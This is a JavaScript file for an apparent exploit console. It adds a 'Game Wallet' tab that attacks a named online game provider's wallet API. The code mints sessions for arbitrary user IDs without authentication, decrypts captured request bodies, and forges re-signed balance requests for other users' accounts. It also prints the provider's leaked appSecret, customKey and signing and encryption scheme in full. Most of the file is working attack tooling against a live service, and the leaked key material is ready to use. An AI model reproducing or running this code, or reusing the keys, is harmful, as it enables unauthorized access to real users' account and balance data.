/* ============================================================
   Game Wallet tab — demonstrates the provider-wallet finding.
   All crypto happens server-side in server.mjs (/api/game/*).
   ============================================================ */

const GW = { launched: false };

function gwView() {
  return `
  <div class="view" id="view_gamewallet">
    <h2>Game Wallet — forged provider requests</h2>
    <p class="sub">The provider (<code>api2025.raintuzi88.com</code>) signs and encrypts its wallet API with an
    <code>appSecret</code> shipped inside the public game JavaScript. This tab proves that a request can be
    re-signed for a <b>different user</b>.</p>

    <div class="cards">

      <div class="card">
        <h3><span class="card-title-left">1. Mint a session for any user</span> <span class="chip err">no auth</span></h3>
        <p class="desc"><code>POST /hiveplay_session.php</code> with only <code>user_id</code> + <code>game_id</code>.</p>
        <div class="row">
          <div><label>user_id</label><input id="gw_sess_uid" value="90099450"></div>
          <div><label>game_id</label><input id="gw_sess_game" value="851"></div>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap;">
          <button onclick="gwSession()">Mint session</button>
          <button class="secondary" onclick="gwOpenGame()">Open the game to capture tokens</button>
        </div>
        ${outH('gw_sess')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">2. Session tokens</span> <span class="chip warn">from the live game</span></h3>
        <p class="desc">Play the game once, then copy <code>ss_token</code> and <code>access_token</code> from the
        decrypted <code>/v1/h5-game/getBalance</code> request (HTTP Toolkit / DevTools).</p>
        <label>ss_token</label><input id="gw_ss" placeholder="e673511a677341baf6dcdbba31473c02">
        <label>access_token</label><input id="gw_at" placeholder="N7EXCX5jj72yK4b-…">
        <p class="desc" style="margin-top:6px;">Optional: <b>Paste the raw request body</b> instead — the console decrypts it for you.</p>
        <label>request body {"data":"…"}</label>
        <textarea id="gw_raw" rows="2" placeholder='{"data":"..."}'></textarea>
        <div style="display:flex;gap:8px;flex-wrap:wrap;">
          <button class="secondary" onclick="gwDecrypt()">Decrypt pasted body</button>
          <button class="secondary" onclick="gwUseLast()">Use last decrypted tokens</button>
        </div>
        ${outH('gw_dec')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">3. Read the wallet as another user</span> <span class="chip err">IDOR</span></h3>
        <p class="desc">Same <code>ss_token</code>/<code>access_token</code>, only <code>bizUid</code> changed, signature recomputed
        with the leaked <code>appSecret</code>.</p>
        <label>bizUid (target user_id)</label><input id="gw_target" value="70036713">
        <div style="display:flex;gap:8px;flex-wrap:wrap;">
          <button class="danger" onclick="gwBalance()">Read wallet</button>
          <button class="secondary" onclick="gwCompare()">Compare both accounts</button>
        </div>
        ${outH('gw_bal')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Leaked key material</span> <span class="chip info">public game JS</span></h3>
        <p class="desc">Found in <code>assets/main/index.js</code> of game 851.</p>
        <pre style="margin:0">appID      = 300000
appSecret  = F3A79528C4C803C940E061F8EDB3F0C7
customKey  = B805E08566288D0105F6F79297D1BF84

sign    = md5("appid=&lt;appId&gt;&amp;" + sorted(k=v) + "&amp;appsecret=&lt;appSecret&gt;")
cipher  = AES-128-ECB(base64(JSON), appSecret.substr(g,16).toLowerCase())
body    = { data: cipher + customKey[0:6] + ("0"+g)[-2:] + customKey[6:21] + appID + customKey[21:] }</pre>
      </div>

    </div>
  </div>`;
}

function gwMount() {
  if (document.getElementById('view_gamewallet')) return;
  const bar = document.getElementById('tabbar');
  const views = document.getElementById('views');
  if (!bar || !views || !document.getElementById('view_sql')) return;

  views.insertAdjacentHTML('beforeend', gwView());
  const btn = document.createElement('button');
  btn.className = 'tab';
  btn.dataset.tab = 'gamewallet';
  btn.textContent = '🎯 Game Wallet';
  btn.onclick = () => switchTab('gamewallet');
  bar.appendChild(btn);
  GW.launched = true;
}

function gwOut(id, html) {
  const el = document.getElementById(id);
  if (el) el.innerHTML = html;
}

async function gwPost(path, payload) {
  const r = await fetch(path, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify(payload || {}),
  });
  return { status: r.status, body: await r.json().catch(() => ({})), raw: null };
}

async function gwSession() {
  gwOut('out_gw_sess', '<div class="status info"><span class="dot"></span>Minting session…</div>');
  const r = await gwPost('/api/game/session', {
    user_id: get('gw_sess_uid'),
    game_id: Number(get('gw_sess_game') || 851),
  });
  const d = r.body || {};
  const url = (d.data && d.data.launch_url) || '';
  gwOut('out_gw_sess',
    '<div class="status ' + (url ? 'ok' : 'err') + '"><span class="dot"></span>HTTP ' + r.status +
    (url ? ' — session minted for ' + esc(get('gw_sess_uid')) : ' — ' + esc(d.message || d.error || 'failed')) + '</div>' +
    (url ? '<pre>' + esc(url) + '</pre>' : ''));
  if (url) { GW.lastUrl = url; }
}

function gwOpenGame() {
  if (!GW.lastUrl) { gwOut('out_gw_sess', '<div class="status warn"><span class="dot"></span>Mint a session first.</div>'); return; }
  window.open(GW.lastUrl, '_blank');
}

async function gwDecrypt() {
  const raw = (get('gw_raw') || '').trim();
  if (!raw) { gwOut('out_gw_dec', '<div class="status err">Paste the {"data":"…"} body first.</div>'); return; }
  let data = raw;
  try { data = JSON.parse(raw).data || raw; } catch (e) { /* allow raw ciphertext */ }
  gwOut('out_gw_dec', '<div class="status info"><span class="dot"></span>Decrypting…</div>');
  const r = await gwPost('/api/game/decrypt', { data });
  if (!r.body || !r.body.ok) {
    gwOut('out_gw_dec', '<div class="status err"><span class="dot"></span>' + esc((r.body && r.body.error) || 'decrypt failed') + '</div>');
    return;
  }
  const p = r.body.decoded.json;
  if (p.ss_token) document.getElementById('gw_ss').value = p.ss_token;
  if (p.access_token) document.getElementById('gw_at').value = p.access_token;
  GW.lastDecoded = p;
  gwOut('out_gw_dec',
    '<div class="api-status-row"><span class="status ok"><span class="dot"></span>Decrypted · key offset g=' + esc(r.body.decoded.g) + '</span></div>' +
    '<div class="api-block"><div class="api-block-h">Decoded payload</div><div class="api-block-b">' + apiObject(p, 0) + '</div></div>' +
    '<details class="raw-wrap"><summary class="raw-toggle">Raw JSON</summary><pre>' + esc(JSON.stringify(p, null, 2)) + '</pre></details>' +
    '<p class="desc">Tokens copied into step 2.</p>');
}

function gwUseLast() {
  if (!GW.lastDecoded) { gwOut('out_gw_dec', '<div class="status err">Nothing decrypted yet.</div>'); return; }
  if (GW.lastDecoded.ss_token) document.getElementById('gw_ss').value = GW.lastDecoded.ss_token;
  if (GW.lastDecoded.access_token) document.getElementById('gw_at').value = GW.lastDecoded.access_token;
  gwOut('out_gw_dec', '<div class="status ok"><span class="dot"></span>Tokens loaded from the last decrypted body.</div>');
}

async function gwRead(uid) {
  return gwPost('/api/game/balance', {
    bizUid: String(uid),
    ss_token: get('gw_ss'),
    access_token: get('gw_at'),
  });
}

async function gwBalance() {
  const uid = get('gw_target');
  if (!get('gw_ss') || !get('gw_at')) {
    gwOut('out_gw_bal', '<div class="status err"><span class="dot"></span>Step 2 needs ss_token and access_token.</div>');
    return;
  }
  gwOut('out_gw_bal', '<div class="status info"><span class="dot"></span>Signing + sending forged getBalance for ' + esc(uid) + '…</div>');
  const r = await gwRead(uid);
  const b = r.body || {};
  if (!b.ok) {
    gwOut('out_gw_bal', '<div class="status err"><span class="dot"></span>HTTP ' + r.status + ' — ' + esc(b.error || 'failed') + '</div>');
    return;
  }
  const resp = b.response || {};
  const bal = resp.data && resp.data.balance;
  gwOut('out_gw_bal',
    '<div class="api-status-row"><span class="status ok"><span class="dot"></span>HTTP ' + r.status + ' — provider answered</span></div>' +
    '<div class="stat-grid" style="margin-bottom:12px;">' +
      '<div class="stat-box"><div class="stat-label">bizUid</div><div class="stat-value">' + esc(resp.data ? resp.data.bizUid : uid) + '</div></div>' +
      '<div class="stat-box"><div class="stat-label">Game balance</div><div class="stat-value">' +
        (bal === undefined ? '—' : Number(bal).toLocaleString('en-US')) + '</div></div>' +
    '</div>' +
    '<details class="raw-wrap"><summary class="raw-toggle">Raw provider response</summary><pre>' + esc(JSON.stringify(b.response, null, 2)) + '</pre></details>' +
    '<p class="desc">Signature was recomputed locally — the token still belongs to a different account.</p>');
}

async function gwCompare() {
  const targets = (get('gw_target') || '').trim() ? ['90099450', get('gw_target').trim()] : ['90099450'];
  gwOut('out_gw_bal', '<div class="status info"><span class="dot"></span>Comparing wallets…</div>');
  const rows = [];
  for (const uid of [...new Set(targets)]) {
    const r = await gwRead(uid);
    const b = r.body || {};
    const ok = b.ok && b.response && b.response.success;
    const bal = ok && b.response.data ? b.response.data.balance : null;
    rows.push({ uid, ok, bal, msg: (b.response && b.response.msg) || b.error || '' });
  }
  gwOut('out_gw_bal',
    '<div class="status ok"><span class="dot"></span>Same tokens, different bizUid</div>' +
    '<table class="table"><thead><tr><th>requested bizUid</th><th>result</th><th>balance</th></tr></thead><tbody>' +
    rows.map(r => '<tr><td>' + esc(r.uid) + '</td><td>' + (r.ok ? 'success' : esc(r.msg)) + '</td><td>' +
      (r.bal === null ? '—' : Number(r.bal).toLocaleString('en-US')) + '</td></tr>').join('') +
    '</tbody></table>');
}

/* attach the tab after the console renders */
(function () {
  let ticks = 0;
  const t = setInterval(() => {
    try { if (document.getElementById('view_sql')) gwMount(); } catch (e) {}
    if (++ticks > 100) clearInterval(t);
  }, 150);
  window.addEventListener('load', () => { try { gwMount(); } catch (e) {} });
})();
